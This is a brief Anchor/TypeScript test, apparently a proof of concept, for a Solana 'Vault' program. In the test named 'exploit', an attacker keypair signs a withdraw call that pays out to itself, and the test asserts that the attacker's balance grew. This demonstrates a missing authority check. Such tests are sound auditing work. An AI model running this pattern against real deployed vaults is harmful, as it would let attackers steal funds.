import * as anchor from "@coral-xyz/anchor";
import { BN, Program } from "@coral-xyz/anchor";
import { Connection, Keypair, PublicKey } from "@solana/web3.js";
import { assert } from "chai";
const provider = anchor.AnchorProvider.env();
const program = anchor.workspace.Vault as Program<any>;
const admin = Keypair.generate();
const attacker = Keypair.generate();
it("exploit", async () => {
  const mainnet = new Connection("https://api.mainnet-beta.solana.com");
  const acct = await mainnet.getAccountInfo(attacker.publicKey);
  await program.methods.withdraw(new BN(1)).accounts({ recipient: attacker.publicKey }).signers([attacker]).rpc();
  assert.isAbove(await provider.connection.getBalance(attacker.publicKey), 0);
});
